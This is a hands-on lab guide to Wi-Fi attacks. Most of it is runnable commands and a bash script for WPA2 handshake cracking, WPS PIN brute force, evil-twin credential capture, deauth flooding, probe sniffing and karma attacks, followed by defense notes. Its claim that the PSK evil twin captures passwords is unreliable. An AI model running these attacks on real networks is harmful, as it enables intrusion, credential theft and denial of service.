# Wireless Attacks — Local Lab

## Overview

Practice wireless attacks against your **own** access point and devices. You need a Wi-Fi adapter that supports monitor mode and packet injection (Alfa AWUS036ACH, Panda PAU09, or similar).

**WARNING: Only attack your own network and devices. Attacking other networks is a crime.**

---

## 1. Prepare Your Adapter

### Check if your adapter supports monitor mode

```bash
iw list | grep -A 10 "Supported interface modes"
# Look for: "monitor"
```

### Enable monitor mode

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up

# Verify
iw dev wlan0 info
# Type should be: monitor
```

### Install tools

```bash
sudo apt install -y aircrack-ng reaver wash bully pixiewps hostapd dnsmasq mdk4
```

---

## 2. WPA2 Handshake Capture & Cracking

### Step 1 — Scan for targets

```bash
sudo airodump-ng wlan0
```

Note: BSSID, Channel, and ESSID of your target AP (your own router).

### Step 2 — Capture traffic on target channel

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0
```

### Step 3 — Deauth a client to force reconnection

```bash
sudo aireplay-ng -0 2 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0
```

This sends 2 deauth packets. The client reconnects, and you capture the 4-way handshake.

### Step 4 — Verify handshake captured

```bash
aircrack-ng capture-01.cap
# Should show "1 handshake" or "WPA handshake: AA:BB:CC:DD:EE:FF"
```

### Step 5 — Crack the password

```bash
# With a wordlist
aircrack-ng -w /usr/share/wordlists/rockyou.txt.gz capture-01.cap

# Or with Hashcat (GPU accelerated)
# Convert to hashcat format
cap2hccapx capture-01.cap capture.hccapx
hashcat -m 2500 capture.hccapx /usr/share/wordlists/rockyou.txt
```

---

## 3. WPS PIN Attack

### Scan for WPS-enabled APs

```bash
sudo wash -i wlan0
```

### Brute force WPS PIN (Pixie Dust)

```bash
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -vv -K

# Or with bully
sudo bully -b AA:BB:CC:DD:EE:FF -d -v wlan0
```

Some routers have WPS lockout. Wait 30-60 seconds between attempts.

---

## 4. Evil Twin Attack

Clone a legitimate AP and capture credentials when clients connect to your fake.

### Step 1 — Install hostapd-wpe (captures credentials)

```bash
sudo apt install -y hostapd-wpe
```

### Step 2 — Clone the legitimate AP

```bash
# Scan target
sudo airodump-ng wlan0

# Create config
sudo tee /etc/hostapd-wpe/hostapd-wpe.conf <<EOF
interface=wlan0
driver=nl80211
ssid=LegitimateAPName
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=3
wpa_passphrase=fake
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
EOF
```

### Step 3 — Deauth clients from real AP

```bash
sudo aireplay-ng -0 5 -a REAL_AP_BSSID wlan0
```

Clients will reconnect to your evil twin (same SSID, stronger signal). If they enter the password, hostapd-wpe captures it.

---

## 5. Deauth Attack (Denial of Service)

### Deauth all clients

```bash
sudo aireplay-ng -0 0 -a AA:BB:CC:DD:EE:FF wlan0
# -0 0 means continuous
```

### Deauth a specific client

```bash
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0
```

### Using mdk4 (more aggressive)

```bash
# Deauth all clients from all APs
sudo mdk4 wlan0 d -B /tmp/bssid.txt

# Authentication flood (DoS)
sudo mdk4 wlan0 a -a AA:BB:CC:DD:EE:FF
```

---

## 6. Probe Request Sniffing

See what devices around you are broadcasting (past SSIDs, MAC addresses):

```bash
sudo tcpdump -i wlan0 -e -n 'type mgt subtype probe-req'
```

Example output:

```
12:34:56:78:90:AB > ff:ff:ff:ff:ff:ff Probe Request (STarbucks_WiFi)
12:34:56:78:90:AB > ff:ff:ff:ff:ff:ff Probe Request (HomeNetwork)
```

This reveals everywhere a device has connected before.

---

## 7. Karma Attack

Respond to ANY probe request, making every device think your fake AP is a network they've connected to before.

```bash
# Using hostapd-karma (patch required)
# Or bettercap
sudo bettercap -eval "set wifi.ap.ssid KarmaAP; wifi.ap on"
```

---

## 8. Full Attack Workflow

```bash
#!/bin/bash
# Lab: Capture and crack your own WPA2 network

INTERFACE="wlan0"
TARGET_BSSID="AA:BB:CC:DD:EE:FF"
TARGET_CHANNEL="6"
WORDLIST="/usr/share/wordlists/rockyou.txt"

# Enable monitor mode
sudo ip link set $INTERFACE down
sudo iw dev $INTERFACE set type monitor
sudo ip link set $INTERFACE up

# Scan and capture
echo "Capturing on channel $TARGET_CHANNEL..."
sudo airodump-ng -c $TARGET_CHANNEL --bssid $TARGET_BSSID -w lab $INTERFACE &
AIRODUMP_PID=$!

# Wait for clients
sleep 10

# Deauth to get handshake
echo "Sending deauth to capture handshake..."
sudo aireplay-ng -0 3 -a $TARGET_BSSID $INTERFACE

sleep 5

# Stop capture
kill $AIRODUMP_PID

# Check for handshake
if aircrack-ng lab-01.cap 2>&1 | grep -q "handshake"; then
    echo "Handshake captured! Cracking..."
    aircrack-ng -w $WORDLIST lab-01.cap
else
    echo "No handshake captured. Try again."
fi
```

---

## 9. Tools Summary

| Tool | Purpose |
|---|---|
| `airodump-ng` | Wi-Fi network scanning and packet capture |
| `aireplay-ng` | Packet injection (deauth, fake auth) |
| `aircrack-ng` | WEP/WPA key cracking |
| `reaver` / `bully` | WPS PIN brute force |
| `pixiewps` | WPS offline PIN attack (Pixie Dust) |
| `hostapd-wpe` | Evil twin AP with credential capture |
| `mdk4` | Wireless DoS and exploitation |
| `bettercap` | All-in-one MITM and Wi-Fi framework |
| `wash` | WPS scanner |
| `kismet` | Wireless IDS and sniffer |

---

## Defense Notes

- **Use WPA3** — not vulnerable to handshake cracking
- **Disable WPS** — prevents PIN brute force
- **Enable PMF (Protected Management Frames / 802.11w)** — prevents deauth attacks
- **Reduce transmit power** — makes evil twin harder
- **Use a wired connection** for sensitive work
- **Change your Wi-Fi password regularly**
- After practicing these attacks on your own lab, apply the defenses
